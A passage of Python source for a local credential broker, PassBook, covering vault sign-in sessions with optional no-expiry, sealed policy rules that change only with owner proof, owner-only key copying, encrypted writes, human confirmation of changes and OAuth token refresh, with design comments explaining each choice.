    extra = dict(payload.get("env")) if isinstance(payload.get("env"), Mapping) else {}
    extra.update(HIVE_HOME=str(store_root(root)), HIVE_WORKSPACE=workspace, HIVE_WORKSPACE_ID=workspace)
    return extra


def _vault_root(workspace: str = "") -> Path | None:
    """Where one workspace's vault and store live, together."""
    try:
        import passbook_vault

        return passbook_vault.workspace_root(workspace or _here())
    except Exception:  # noqa: BLE001
        return None

# A sign-in that does not end until somebody ends it.
#
# The old default closed the vault after eight hours, on the reasoning that a
# walked-away-from laptop should close itself. That reasoning is about a person
# at a desk, and it is wrong for what this machine actually does: agents read
# credentials overnight and at weekends, and a vault that locks itself at 2am
# does not protect anything — it stops the work and teaches whoever owns it to
# stop sealing the store.
#
# Nothing is weakened by it that was not already true. The data key lives in
# this process and nowhere else, so it goes when the broker does, and it never
# survives a reboot however long the session was for. What ends now is the
# timer, not the boundary.
SESSION_FOREVER = 0
DEFAULT_SESSION_SECONDS = SESSION_FOREVER

# What somebody types to ask for it, on the command line or in the window.
FOREVER_WORDS = frozenset({"always", "forever", "never", "none", "0", "no-expiry"})


# ── the rules in force (passbook_rules.py) ─────────────────────────────────
#
# While the machine store's vault is open, the rules this broker enforces are the copy it sealed under a key
# derived from the data key, held here in memory. The policy file is where a change is proposed, and a
# proposal is put in force only with proof of the owner. See passbook_rules.py for why, and for what this
# does not do.
#
# `PASSBOOK_RULES_CHECK=off` in the BROKER's environment turns it off: the file is then the policy, as before.
# It is read here and not from a request, so a caller cannot switch it off for itself. The test suite sets it,
# because nearly every test writes the policy file and expects the next request to obey it.

RULES_CHECK_ENV = "PASSBOOK_RULES_CHECK"
OWNER_TICKET_SECONDS = 15 * 60
_RULES_LOCK = threading.Lock()
# By store root: {"key": the MAC key, "policy": the rules in force, "note": how they came to be in force}.
_RULES: dict[str, dict[str, Any]] = {}
# Tickets handed to a caller that just proved it is the owner: token -> when it stops standing in for that.
_OWNER_TICKETS: dict[str, float] = {}


def _rules_on() -> bool:
    return os.environ.get(RULES_CHECK_ENV, "").strip().lower() not in {"off", "0", "no", "false"}


def _rules_open(dek: bytes, root: Path | None) -> None:
    """Take up the sealed rules as the machine store's vault opens. Never fails a sign-in.

    With no sealed copy this key vouches for, the policy file is taken as the rules and sealed, and that is
    written into the record: it is what a first sign-in after this feature looks like, and also what a
    sign-in looks like after somebody removed the sealed copy. The two cannot be told apart from here, so
    both are said, where the owner reads what happened on their machine.
    """
    if not _rules_on():
        return
    try:
        import hashlib
        import hmac as _hmac
        import passbook_rules

        key = _hmac.new(bytes(dek), b"passbook/v2/rules", hashlib.sha256).digest()
        place = store_root(root)
        held = passbook_rules.open_sealed(place, key)
        note = ""
        if held is None:
            note = "replaced" if passbook_rules.seal_path(place).exists() else "first"
            held = access.read_policy_file(root)
            passbook_rules.write_sealed(place, held, key)
        with _RULES_LOCK:
            _RULES[str(place)] = {"key": key, "policy": held, "note": note}
        access.set_session_key(key)
        if note:
            _record("write", ["*"], app="passbook-rules", granted=True, root=root,
                    reason=("the rules were taken from the policy file at sign-in: "
                            + ("their sealed copy was unreadable or not this vault's"
                               if note == "replaced" else "there was no sealed copy yet")))
    except Exception:  # noqa: BLE001
        pass


def _rules_close() -> None:
    with _RULES_LOCK:
        _RULES.clear()
        _OWNER_TICKETS.clear()
    access.set_session_key(None)


def _enforced_policy(root: Path | None = None) -> dict[str, Any] | None:
    """The rules in force, or None when nothing is sealed (a locked vault, the check off)."""
    with _RULES_LOCK:
        held = _RULES.get(str(store_root(root)))
        if held is None:
            return None
        return access.upgrade_policy(json.loads(json.dumps(held["policy"])))


def _write_rules(policy: Mapping[str, Any], root: Path | None) -> None:
    """A change this broker makes itself (a guard that arrived from a paired machine): written, and in force."""
    access.write_policy(policy, root)
    with _RULES_LOCK:
        held = _RULES.get(str(store_root(root)))
        if held is None:
            return
        import passbook_rules

        held["policy"] = access.read_policy_file(root)
        passbook_rules.write_sealed(store_root(root), held["policy"], held["key"])


def _owner_proof(payload: Mapping[str, Any], root: Path | None,
                 caller: Mapping[str, Any] | None = None) -> tuple[str, str]:
    """(how the caller proved it is the owner, "") or ("", why not).

    A ticket, the vault's password, a passkey, the recovery code, or Touch ID in PassBook's own window.
    Nothing the caller says about itself.

    Touch ID is the one of these the broker cannot check for itself. It is taken on the same footing as a
    standing approval given in the window (`_answer_proof`): the command came straight from the signed
    PassBook app, which runs its own command line only when its window is pressed and asks for Touch ID
    before it sends `window` (main.rs, `rules_confirm_touch_id`). Liam, 2026-12-05, asked that this screen
    offer what the others do. A program running as the owner can set `window` too; what it cannot do is be
    the signed app's child, which the system answers, not the caller. Where signatures cannot be asked
    about, it is refused: there is nothing to lean on but the caller's word.
    """
    now = time.time()
    offered = str(payload.get("ticket") or "")
    with _RULES_LOCK:
        for token in [token for token, until in _OWNER_TICKETS.items() if until <= now]:
            del _OWNER_TICKETS[token]
        for token in list(_OWNER_TICKETS):
            if offered and secrets.compare_digest(token, offered):
                _OWNER_TICKETS[token] = now + OWNER_TICKET_SECONDS
                return "ticket", ""
    if payload.get("window"):
        if caller and _answered_through(caller, [], "") == "PassBook window":
            return "Touch ID in the PassBook window", ""
        return "", ("Touch ID approves a change to the rules only in PassBook's own window. "
                    "Approve it there, or with the vault's password.")
    if payload.get("password"):
        if _owner_password_ok(str(payload["password"]), passbook.ROOT_WORKSPACE_ID, root):
            return "password", ""
        return "", "That is not the password for this vault, so nothing was changed."
    try:
        import passbook_vault

        source = _workspace_environ(passbook.ROOT_WORKSPACE_ID, root)
        vault_root = passbook_vault.workspace_root(passbook.ROOT_WORKSPACE_ID, source)
        profile = passbook_vault.active_profile_id(root=vault_root)
        how, opened = "", b""
        if payload.get("recovery"):
            how, opened = "recovery", passbook_vault.unlock_with_recovery(
                profile, str(payload["recovery"]), root=vault_root)
        elif payload.get("prf_secret") and payload.get("credential_id"):
            raw = str(payload["prf_secret"])
            how, opened = "passkey", passbook_vault.unlock_with_passkey(
                profile, credential_id=str(payload["credential_id"]),
                prf_secret=base64.urlsafe_b64decode(raw + "=" * (-len(raw) % 4)), root=vault_root)
        if how:
            if _is_the_held_key(opened, passbook.ROOT_WORKSPACE_ID):
                return how, ""
            return "", "That did not open this vault, so nothing was changed."
    except Exception:  # noqa: BLE001 — a wrong code and a missing vault are both "no"
        return "", "That did not open this vault, so nothing was changed."
    return "", ("A change to the rules needs the owner's approval: PassBook's password, a passkey, "
                "the recovery code, or Touch ID in PassBook's window.")


def _owner_ticket() -> str:
    token = secrets.token_urlsafe(32)
    with _RULES_LOCK:
        _OWNER_TICKETS[token] = time.time() + OWNER_TICKET_SECONDS
    return token


def _rules_status(root: Path | None) -> dict[str, Any]:
    import passbook_rules

    with _RULES_LOCK:
        held = _RULES.get(str(store_root(root)))
        in_force = dict(held["policy"]) if held else None
        note = held["note"] if held else ""
    if in_force is None:
        return {"ok": True, "sealed": False, "pending": False, "changes": []}
    proposed = access.read_policy_file(root)
    same = passbook_rules.canonical(proposed) == passbook_rules.canonical(in_force)
    return {"ok": True, "sealed": True, "pending": not same, "note": note,
            "changes": [] if same else passbook_rules.changes(in_force, proposed),
            "digest": passbook_rules.digest(proposed)}


def _rules_op(payload: Mapping[str, Any], root: Path | None,
              caller: Mapping[str, Any] | None) -> dict[str, Any]:
    import passbook_rules

    step = str(payload.get("step") or "status")
    if step == "get":
        return {"ok": True, "sealed": _enforced_policy(root) is not None, "policy": _enforced_policy(root)}
    if step == "status":
        return _rules_status(root)
    status = _rules_status(root)
    if not status["sealed"]:
        return {"ok": False, "code": "not-sealed",
                "error": "The rules are sealed while this vault is open. Sign in first:  passbook signin"}
    if step == "discard":
        # Putting the file back to the rules in force loosens nothing, so it asks for nothing.
        if status["pending"]:
            access.write_policy(_enforced_policy(root) or {}, root)
            _record("write", ["*"], app="passbook-rules", granted=True, root=root,
                    reason="a waiting change to the rules was discarded")
        return {"ok": True, "discarded": bool(status["pending"])}
    if step == "ticket":
        proof, why = _owner_proof(payload, root, caller)
        if not proof:
            return {"ok": False, "code": "owner-required", "error": why}
        return {"ok": True, "ticket": _owner_ticket() if proof != "ticket" else str(payload.get("ticket"))}
    if step != "accept":
        return {"ok": False, "error": f"unknown rules step {step!r}"}
    expect = str(payload.get("expect") or "")
    if expect and expect != status["digest"]:
        return {"ok": False, "code": "changed", "changes": status["changes"], "digest": status["digest"],
                "error": "The rules were changed again after that was asked, so nothing was approved. "
                         "Look at what is waiting now."}
    proof, why = _owner_proof(payload, root, caller)
    if not proof:
        return {"ok": False, "code": "owner-required", "error": why,
                "changes": status["changes"], "digest": status["digest"], "pending": status["pending"]}
    answer: dict[str, Any] = {"ok": True, "changed": bool(status["pending"]), "changes": status["changes"]}
    if status["pending"]:
        proposed = access.read_policy_file(root)
        with _RULES_LOCK:
            held = _RULES.get(str(store_root(root)))
            if held is not None:
                held["policy"] = proposed
                held["note"] = ""
                passbook_rules.write_sealed(store_root(root), proposed, held["key"])
        said = "; ".join(status["changes"][:3]) + (f"; and {len(status['changes']) - 3} more"
                                                   if len(status["changes"]) > 3 else "")
        _record("write", ["*"], app="passbook-rules", granted=True, root=root,
                reason=f"rules put in force by the owner ({proof}): {said}"[:200])
    if payload.get("want_ticket") and proof != "ticket":
        answer["ticket"] = _owner_ticket()
    return answer


def _ledger_key(dek: bytes) -> bytes:
    """The key this service vouches for the access record with (passbook_stamp, "a head only the signed-in
    service can write"). Derived from the vault's data key, so it exists only here and only while signed in."""
    import hashlib
    import hmac as _hmac

    return _hmac.new(bytes(dek), b"passbook/v2/ledger-head", hashlib.sha256).digest()


# Repeated unlocks while an archive is being checked share one reader per store.
_RECORD_CHECK_LOCK = threading.Lock()
_RECORD_CHECKS: dict[Path, set[str]] = {}


def _report_record_check(found: Mapping[str, Any], root: Path) -> None:
    if found.get("state") == "altered":
        _record("denied", ["*"], app="passbook-record", granted=False,
                reason=f"the access record failed its check at sign-in: {found['detail']}"[:200], root=root)


def _check_record_in_background(root: Path, head: str) -> None:
    import passbook_stamp

    def check() -> None:
        while True:
            with _RECORD_CHECK_LOCK:
                pending = _RECORD_CHECKS[root]
                if not pending:
                    del _RECORD_CHECKS[root]
                    return
                heads = pending.copy()
                pending.clear()
            try:
                found = passbook_stamp.verify_recorded_heads(heads, root=root)
            except Exception:  # A malformed archive must never leave the reader stuck.
                found = {"state": "altered", "detail": "The access record could not be verified."}
            _report_record_check(found, root)

    with _RECORD_CHECK_LOCK:
        if root in _RECORD_CHECKS:
            _RECORD_CHECKS[root].add(head)
            return
        _RECORD_CHECKS[root] = {head}
        threading.Thread(target=check, name="passbook-record-check", daemon=True).start()


def _vouch_for_the_record(dek: bytes | None, root: Path | None) -> None:
    """Authenticate the old head now. Reading years of history must not delay an unlock."""
    try:
        import hashlib
        import hmac as _hmac
        import passbook_stamp

        if dek is None:
            passbook_stamp.set_head_signer(None)
            return
        key = _ledger_key(dek)
        place = store_root(root)
        head = passbook_stamp.start_head_signing(
            lambda proof_hash: _hmac.new(key, str(proof_hash).encode("utf-8"), hashlib.sha256).hexdigest(),
            root=place)
        if isinstance(head, str):
            _check_record_in_background(place, head)
        else:
            _report_record_check(head, place)
    except Exception:  # noqa: BLE001 — a sign-in never fails over the record's bookkeeping
        pass


def _forget_dek(workspace: str = "") -> bool:
    """Drop one workspace's key, or every one. True if anything was held.

    Overwrites the bytes we are allowed to overwrite before dropping them.
    """
    names = [workspace] if workspace else list(_VAULT_STATE)
    if passbook.ROOT_WORKSPACE_ID in names and passbook.ROOT_WORKSPACE_ID in _VAULT_STATE:
        _vouch_for_the_record(None, None)
        _rules_close()
    dropped = False
    for name in names:
        session = _VAULT_STATE.pop(name, None)
        if session is None:
            continue
        dropped = True
        holder = session.get("dek")
        if isinstance(holder, bytearray):
            for index in range(len(holder)):
                holder[index] = 0
    return dropped


def _held_dek(workspace: str = "") -> tuple[bytes | None, str]:
    """The data key for one workspace, or (None, "") when locked or expired.

    An `expires` of zero is a session with no end, not one that ended in 1970.
    There is no state where the key is held and the field is missing: it is
    written by the same update that puts the key there.
    """
    name = workspace or _here()
    with _VAULT_LOCK:
        session = _VAULT_STATE.get(name)
        if not session:
            return None, ""
        expires = float(session.get("expires", 0))
        if expires and time.time() >= expires:
            _forget_dek(name)
            return None, ""
        return bytes(session["dek"]), str(session.get("profile", ""))


_GUARD_SYNC_PREFIX = "PASSBOOK_GUARD_SYNC_"


def _unsealer(values: dict[str, str], workspace: str = "", *, guardsync: bool = False) -> dict[str, str]:
    """Installed into `passbook` so every read through this process can open.

    Never this machine's guard-sync keys (passbook_guardsync), except for the guard-sync steps themselves
    (`guardsync`): no request, `run`, proxy or standing read may receive the keys that open what paired machines
    send, or the list of machines this one seals to."""
    if not guardsync:
        values = {name: value for name, value in values.items() if not name.startswith(_GUARD_SYNC_PREFIX)}
    try:
        import passbook_vault
    except ImportError:
        passbook_vault = None
    if passbook_vault is not None:
        dek, profile = _held_dek(workspace or _here())
        values = passbook_vault.unseal_mapping(values, dek, profile_id=profile)
    if any(value.startswith("hive-sealed:v1:") for value in values.values()):
        try:
            import passbook_seal

            values = passbook_seal.unseal_all(values)
        except Exception:  # noqa: BLE001 — a legacy store stays shut without its factor
            pass
    return {name: value for name, value in values.items() if not value.startswith("hive-sealed:")}


def _repair_plaintext(payload, root):
    """Rewrap only named, unexpected plaintext in the already open local vault."""
    import passbook_vault as vault
    keys = payload.get("keys")
    workspace = _here(root)
    if (payload.get("workspace") != workspace or not isinstance(keys, list) or not keys
            or any(not isinstance(k, str) or not passbook._KEY.fullmatch(k)
                   or k.startswith(_GUARD_SYNC_PREFIX) for k in keys)):
        return {"ok": False, "error": "Choose entries in the current workspace."}
    dek, profile = _held_dek(workspace)
    if not dek:
        return {"ok": False, "error": "Unlock this vault first."}
    path = passbook.workspace_env_path(workspace, _workspace_environ(workspace, root))
    result = vault.seal_store(dek, profile_id=profile, root=path.parent, path=path, repair=keys)
    return {"ok": result["ok"], "sealed": result["sealed"], "detail": result["detail"]}


def _owner_copy(payload, root, caller):
    """Only the signed Mac app connects directly after a fresh local authentication.

    Never accept a subprocess, an app name, a policy ticket or a claimed biometric
    result. This operation does not change agent rights or create a grant.
    """
    import passbook_peer
    from passbook_managed_use import _values

    pid = (caller or {}).get("pid")
    if (not pid or caller.get("status") != "verified"
            or passbook_peer.satisfies(pid, passbook_peer.PASSBOOK_APP) is not True):
        return {"ok": False, "error": "Copy requires the signed PassBook window."}
    name = payload.get("name")
    workspace = _here(root)
    if (not isinstance(name, str) or not passbook._KEY.fullmatch(name)
            or name.startswith(_GUARD_SYNC_PREFIX) or payload.get("workspace") != workspace):
        return {"ok": False, "error": "Reopen this key in the current workspace."}
    # A guard (`passbook guard`) says where agents and programs may take a key. This is its owner, in PassBook's own
    # signed window, after Touch ID, so it does not apply (Liam, 2026-12-25: "just keep keys locked with Touch ID").
    if reads_mode(read_policy(root)) == "sealed":
        return {"ok": False, "error": "This computer is set never to show or copy key values."}
    dek, profile = _held_dek(workspace)
    if not dek or profile != payload.get("profile"):
        return {"ok": False, "error": "Unlock the selected vault before copying."}
    value = _values(store_root(root), workspace, [name], sys.modules[__name__]).get(name)
    held, current = _held_dek(workspace)
    if not value or not held or current != profile or not secrets.compare_digest(held, dek):
        return {"ok": False, "error": "This key is unavailable in the signed-in workspace."}
    _record("reveal", [name], app="PassBook", granted=True, reason="Shown to its owner after Touch ID" if payload.get("purpose") == "show"
            else "Authenticated clipboard copy",
            workspace=workspace, root=root)
    return {"ok": True, "value": value}


def _seal_values(payload: Mapping[str, Any], root: Path | None,
                 caller: Mapping[str, Any] | None) -> dict[str, Any]:
    """Write named values into the store, sealed with the data key held here.

    The gap this fills: a sealed store had no way to accept a new value and stay
    sealed. `set_values` writes what it is given, and only the broker holds the
    key, so anything writing to a sealed store wrote plaintext beside the
    ciphertext and left the store half and half — a state nobody chose and
    nothing reports.

    That is not a theoretical wart. Fleet env replication writes peer values
    straight into the file, so a machine that sealed its store had it quietly
    unsealed one key at a time by its own peers.

    Values arrive over the same 0600 socket a sign-in uses and leave as
    ciphertext. Refused when the vault is shut, because sealing without the key
    would mean inventing one.
    """
    try:
        import passbook_vault
    except ImportError:
        return {"ok": False, "error": "this build has no vault support"}

    incoming = payload.get("values")
    if not isinstance(incoming, dict) or not incoming:
        return {"ok": False, "error": "no values to seal"}

    workspace = str(payload.get("workspace") or "").strip() or _here(root)
    try:
        source = _workspace_environ(workspace, root)
    except ValueError:
        return {"ok": False, "error": "invalid workspace"}
    dek, profile = _held_dek(workspace)
    if dek is None:
        return {"ok": False, "error": "the vault is shut, so nothing can be sealed"}

    app = str(payload.get("app") or "passbook")
    sealed: dict[str, str] = {}
    readable: dict[str, str] = {}
    for name, value in incoming.items():
        name = str(name)
        if not isinstance(value, str) or not value:
            continue
        if name.startswith(_GUARD_SYNC_PREFIX):
            # Written only by the guard-sync steps, after a password check: a caller writing the list of paired
            # machines here would pair a device of its own without one.
            continue
        # Already sealed by someone else's key is not something to re-wrap: it
        # would be wrapped around a blob rather than a secret.
        if passbook_vault.is_sealed(value) or passbook_vault.is_sealed_v1(value):
            continue
        if name in getattr(passbook_vault, "NEVER_SEALED", ()):
            # PassBook's own record of where keys went. It arrives here from
            # sync like any other key, and sealed it is unreadable to the CLI
            # that maintains it. Written as it came.
            readable[name] = value
            continue
        sealed[name] = passbook_vault.seal_value(name, value, dek, profile_id=profile)
    if readable:
        try:
            passbook.set_values(readable, overwrite=True, exact=True,
                                workspace_id=workspace, environ=source)
        except Exception as error:  # noqa: BLE001 — surface, never crash the daemon
            return {"ok": False, "error": str(error)}
    if not sealed:
        return {"ok": True, "sealed": [], "written": sorted(readable),
                "detail": "nothing needed sealing"}

    try:
        result = passbook.set_values(sealed, overwrite=True, exact=True,
                                     workspace_id=workspace, environ=source)
    except Exception as error:  # noqa: BLE001 — surface, never crash the daemon
        return {"ok": False, "error": str(error)}

    import passbook_sync
    passbook_sync.touch_meta(Path(result["path"]), [*sealed, *readable])
    _record("write", sorted(sealed), app=app, granted=True,
            reason=f"sealed {len(sealed)} value(s) on write", workspace=workspace, root=root)
    return {"ok": True, "sealed": sorted(sealed), "path": result.get("path", ""),
            "written": sorted({*sealed, *readable})}


def _confirm(payload: Mapping[str, Any], root: Path | None,
             caller: Mapping[str, Any] | None) -> dict[str, Any]:
    """Hold a CHANGE until a person approves it.

    The read path asks when a key's mode says `ask`. This is the same machinery
    pointed at writes: a store whose values cannot be read is a different
    property from a store whose contents cannot change quietly, and only the
    second one catches an agent helpfully "fixing" a credential.

    The broker does not perform the change. It answers yes or no and the caller
    does the work, which keeps one writer rather than two.
    """
    kind = str(payload.get("kind") or "").strip().lower()
    if kind not in access.CONFIRM_OPS:
        return {"ok": False, "error": f"{kind or 'that'} is not a change this can confirm"}
    policy = read_policy(root)
    if not access.needs_confirmation(kind, policy):
        return {"ok": True, "decision": "approve", "why": "confirmation is not required"}

    app = str(payload.get("app") or "unknown")
    keys = sorted({str(k).strip() for k in (payload.get("keys") or []) if str(k).strip()})
    reason = str(payload.get("reason") or "")[:200]
    workspace = str(payload.get("workspace") or "") or _here(root)
    request_id, event = _queue(app, keys, reason, kind=kind, workspace=workspace, root=root, caller=caller)
    decision = _await_decision(request_id, event)
    granted = decision == "approve"
    _record("approve" if granted else "denied", keys or ["*"], app=app, granted=granted,
            reason=f"{kind}: {decision}", workspace=workspace, root=root)
    if decision == "timeout":
        return {"ok": False, "decision": "timeout",
                "error": "Nobody answered in time, so nothing was changed."}
    return {"ok": granted, "decision": decision,
            "error": "" if granted else "That change was declined."}


def _signin(payload: Mapping[str, Any], root: Path | None,
            caller: Mapping[str, Any] | None) -> dict[str, Any]:
    try:
        import passbook_vault
    except ImportError:
        return {"ok": False, "error": "this build has no vault support"}

    # The workspace decides which vault this is about. `root` is the machine's
    # store directory and stays what it always was; a workspace's own vault
    # sits beside its own `.env`, which for `main` is the same place.
    workspace = str(payload.get("workspace") or "").strip() or _here(root)
    try:
        source = _workspace_environ(workspace, root)
        vault_root = passbook_vault.workspace_root(workspace, source)
    except Exception as error:  # noqa: BLE001
        return {"ok": False, "error": f"no such workspace: {workspace} ({error})"}
    profile = str(payload.get("profile") or "").strip() \
        or passbook_vault.active_profile_id(root=vault_root)
    if not profile:
        return {"ok": False,
                "error": f"{workspace} has no key of its own yet — create one first"}
    asked = str(payload.get("duration") or "").strip().lower()
    try:
        if not asked:
            # No duration named means "same as this workspace is already on".
            # Without that, signing in again — to switch profile, or after
            # adding a passkey — silently turned a session somebody had
            # deliberately time-boxed to an hour into one that never ends.
            with _VAULT_LOCK:
                held = _VAULT_STATE.get(workspace) or {}
                seconds = held.get("asked", DEFAULT_SESSION_SECONDS)
        elif asked in FOREVER_WORDS:
            seconds = SESSION_FOREVER
        else:
            seconds = access.parse_duration(asked)
    except ValueError as error:
        return {"ok": False, "error": str(error)}

    try:
        if payload.get("password"):
            dek = passbook_vault.unlock_with_password(profile, str(payload["password"]),
                                                      root=vault_root)
            factor = "password"
        elif payload.get("prf_secret"):
            dek = passbook_vault.unlock_with_passkey(
                profile, credential_id=str(payload.get("credential_id") or ""),
                prf_secret=base64.urlsafe_b64decode(
                    str(payload["prf_secret"]) + "=" * (-len(str(payload["prf_secret"])) % 4)),
                root=vault_root)
            factor = "passkey"
        elif payload.get("device"):
            selected_factor = str(payload.get("device_factor") or "")
            # A key the PassBook app keeps arrives with the request, from the app, for this one opening
            # (passbook_vault, "a device key the PassBook app holds"). With none, only a key in this machine's
            # keystore can open anything.
            supplied = str(payload.get("device_key") or "")
            try:
                handed = base64.urlsafe_b64decode(supplied + "=" * (-len(supplied) % 4)) if supplied else b""
            except ValueError:
                handed = b"\x00"
            dek = passbook_vault.unlock_with_device(profile, root=vault_root,
                    **({"factor_id": selected_factor} if selected_factor else {}),
                    **({"key": handed} if supplied else {}))
            factor = "device"
        elif payload.get("recovery"):
            dek = passbook_vault.unlock_with_recovery(profile, str(payload["recovery"]),
                                                      root=vault_root)
            factor = "recovery"
        else:
            return {"ok": False, "error": "no factor offered"}
    except passbook_vault.VaultError as error:
        # A failed sign-in is exactly the row an audit wants, and the reason is
        # safe to record: it names a factor, never a secret.
        _record("signin", ["*"], app=str(payload.get("app") or "passbook"), granted=False,
                reason=f"refused: {error}", workspace=workspace, root=root)
        return {"ok": False, "error": str(error)}

    with _VAULT_LOCK:
        # Only this workspace's previous session is replaced. Signing in to one
        # used to close every other, which on a machine where agents are pinned
        # to different workspaces meant opening yours broke theirs.
        _forget_dek(workspace)
        _VAULT_STATE[workspace] = {
            "dek": bytearray(dek), "profile": profile, "factor": factor,
            "workspace": workspace, "opened_at": time.time(),
            "expires": (time.time() + seconds) if seconds else SESSION_FOREVER,
            # What was asked for, not what is left of it: a sign-in that
            # inherits the remaining time would shrink the session every time
            # somebody signed in again.
            "asked": seconds,
        }
    if workspace == passbook.ROOT_WORKSPACE_ID:
        _vouch_for_the_record(dek, root)
        _rules_open(dek, root)
    _refresh_standing(workspace, root)
    span = access.describe_duration(seconds) if seconds else "until it is locked"
    _record("signin", ["*"], app=str(payload.get("app") or "passbook"), granted=True,
            reason=f"{factor} sign-in to {workspace} for {span} "
                   f"[{(caller or {}).get('status', 'unknown')} caller]",
            workspace=workspace, root=root)
    answer = {"ok": True, "profile": profile, "factor": factor, "workspace": workspace,
              "expires_in": seconds,
              "detail": f"Signed in for {span}." if seconds
                        else "Signed in. It stays open until you lock it or the broker stops."}
    if workspace == passbook.ROOT_WORKSPACE_ID and _rules_on():
        rules = _rules_status(root)
        answer["rules"] = {key: rules.get(key) for key in ("sealed", "pending", "note", "changes", "digest")}
        # Signing in with a password, a passkey or the recovery code IS proof of the owner, so the caller
        # that just gave it may have a ticket for the rule changes that follow. A device sign-in is not:
        # anything running as the owner can make one.
        if payload.get("want_ticket") and factor in {"password", "passkey", "recovery"} and rules.get("sealed"):
            answer["ticket"] = _owner_ticket()
    return answer


def _opens_how_many(dek: bytes | None, profile: str, root: Path | None,
                    path: Path | None = None) -> int:
    """How many of the sealed values this session's key can actually open.

    "Unlocked" only ever meant "a data key is held here", and that is not the
    same claim as "the store is readable". Every profile has its own key and
    the profile id is bound into each value, so signing in to the wrong profile
    holds a perfectly good key that opens nothing — and the window said Open
    over a store where every single value stayed unreadable.

    This is the same failure the vault screen already had once, from the other
    direction, and the answer is the same: count it, do not assume it.
    """
    if dek is None:
        return 0
    try:
        import passbook
        import passbook_vault

        target = path if path is not None else (passbook.env_path() if root is None else Path(root) / ".env")
        raw = passbook.parse_env_text(target.read_text(encoding="utf-8"))
        sealed = {name: value for name, value in raw.items()
                  if passbook_vault.is_sealed(value)}
        if not sealed:
            return 0
        return len(passbook_vault.unseal_mapping(sealed, dek, profile_id=profile))
    except Exception:  # noqa: BLE001 — a status call must not fail the window
        return 0


def _vault_status(root: Path | None, workspace: str = "") -> dict[str, Any]:
    try:
        import passbook_vault
    except ImportError:
        return {"ok": True, "supported": False, "unlocked": False}
    try:
        source = _workspace_environ(workspace, root)
        here = source["HIVE_WORKSPACE"]
        target = passbook.workspace_env_path(here, source)
        root = target.parent
    except ValueError:
        return {"ok": False, "error": "invalid workspace"}
    dek, profile = _held_dek(here)
    with _VAULT_LOCK:
        session = _VAULT_STATE.get(here) or {}
        expires = float(session.get("expires", 0))
        factor = str(session.get("factor", ""))
        # Which workspaces are open right now, so the picker can say so on the
        # tiles rather than making somebody click one to find out.
        open_now = sorted(name for name, held in _VAULT_STATE.items()
                          if not (held.get("expires") and time.time() >= held["expires"]))
    state = passbook_vault.status(root=root, path=target)
    return {"ok": True, "supported": True, "unlocked": dek is not None, "profile": profile,
            "workspace": here, "unlocked_workspaces": open_now,
            "factor": factor, "expires_in": max(0, int(expires - time.time())) if expires else 0,
            # Not "is a key held" but "does the key held here open anything".
            "opens": _opens_how_many(dek, profile, root, target),
            "sealed_count": len(state["sealed"]),
            "store": {k: state[k] for k in ("sealed", "legacy_v1", "plaintext", "fully_sealed", "detail")},
            "profiles": state["profiles"], "active": state["active"],
            **({"rules": {key: value for key, value in _rules_status(None).items() if key != "ok"}}
               if _rules_on() else {})}


# ── keeping sign-ins alive ─────────────────────────────────────────────────
#
# An OAuth access token dies on a timer. Whatever created the grant usually
# refreshes it — while that thing is running. The broker is running whenever any
# app on this machine can read a credential at all, which makes it the one place
# where "the token is always live" can actually be true.
#
# So a request that names a grant's access-token key renews it first, if it is
# close enough to expiry to matter. The caller gets a working token and never
# learns that anything happened.

_REFRESH_LOCK = threading.Lock()
_REFRESHING: dict[tuple[str, str], threading.Event] = {}


def _refresh_if_needed(wanted: Iterable[str], root: Path | None, *, workspace: str = "") -> list[str]:
    """Renew requested grants in the store which owns their access token."""
    try:
        import passbook_oauth
    except ImportError:
        return []

    source = _workspace_environ(workspace, root)
    selected = passbook.workspace_env_path(source["HIVE_WORKSPACE"], source)
    remaining = {str(key) for key in wanted}
    renewed: list[str] = []
    # The selected store wins over inherited main values, including a locked
    # override. Never refresh the inherited account behind that override.
    for path in reversed(passbook._scoped_paths(source)):
        try:
            names = set(passbook.parse_env_text(path.read_text(encoding="utf-8")))
        except (OSError, UnicodeError):
            continue
        asked = remaining & names
        remaining -= names
        owner = source["HIVE_WORKSPACE"] if path == selected else passbook.ROOT_WORKSPACE_ID
        for grant in passbook_oauth.read_grants(root=path.parent).get("grants", []):
            if not isinstance(grant, dict) or not grant.get("key_prefix"):
                continue
            try:
                keys = passbook_oauth.grant_keys(grant)
            except passbook_oauth.GrantError:
                continue
            if keys["access_token"] in asked and _renew_one(grant, keys, root, workspace=owner):
                renewed.append(grant.get("id", ""))
    return renewed


def _renew_one(grant: Mapping[str, Any], keys: Mapping[str, str], root: Path | None,
               *, workspace: str = "") -> bool:
    import passbook_oauth

    identifier = str(grant.get("id") or "")
    source = _workspace_environ(workspace, root)
    workspace = source["HIVE_WORKSPACE"]
    target = passbook.workspace_env_path(workspace, source)
    refresh_id = (str(target), identifier)
    # One refresh per grant at a time. Two agents asking at once would otherwise
    # both spend the refresh token, and a provider that rotates them invalidates
    # the loser — disconnecting a grant that was working a second ago.
    with _REFRESH_LOCK:
        running = _REFRESHING.get(refresh_id)
        if running is None:
            running = threading.Event()
            _REFRESHING[refresh_id] = running
            leader = True
        else:
            leader = False
    if not leader:
        running.wait(timeout=HTTP_REFRESH_WAIT)
        return False

    try:
        values = _resolve_values(keys.values(), workspace=workspace, root=root)
        if not passbook_oauth.needs_refresh(grant, values):
            return False
        refresh_token = values.get(keys["refresh_token"], "")
        secret_key = str(grant.get("client_secret_key") or "")
        secret = _resolve_values([secret_key], workspace=workspace, root=root).get(secret_key, "")
        fresh = passbook_oauth.exchange_refresh(grant, refresh_token, root=target.parent,
                                                client_secret=secret)
        raw = passbook.parse_env_text(target.read_text(encoding="utf-8"))
        if any(value.startswith("hive-sealed:") for value in raw.values()) or _held_dek(workspace)[0]:
            result = _seal_values({"workspace": workspace, "values": fresh, "app": "passbook-oauth"}, root, None)
            if not result.get("ok"):
                raise RuntimeError(str(result.get("error") or "could not seal renewed sign-in"))
        else:
            import passbook_sync

            result = passbook.set_values(fresh, overwrite=True, workspace_id=workspace, environ=source)
            passbook_sync.touch_meta(target, result["added"] + result["updated"])
        _record("refresh", [keys["access_token"]], app="passbook-oauth", granted=True,
                reason=f"renewed {identifier}", workspace=workspace, root=root)
        return True
    except Exception as error:  # noqa: BLE001 — a dead grant must not fail the read
        # The caller still gets whatever is stored; a stale token failing at the
        # provider is a better outcome than the whole request erroring here, and
        # the row says which grant needs signing in again.
        _record("refresh", [keys.get("access_token", "*")], app="passbook-oauth", granted=False,
                reason=f"{identifier}: {str(error)[:120]}", workspace=workspace, root=root)
        return False
    finally:
        with _REFRESH_LOCK:
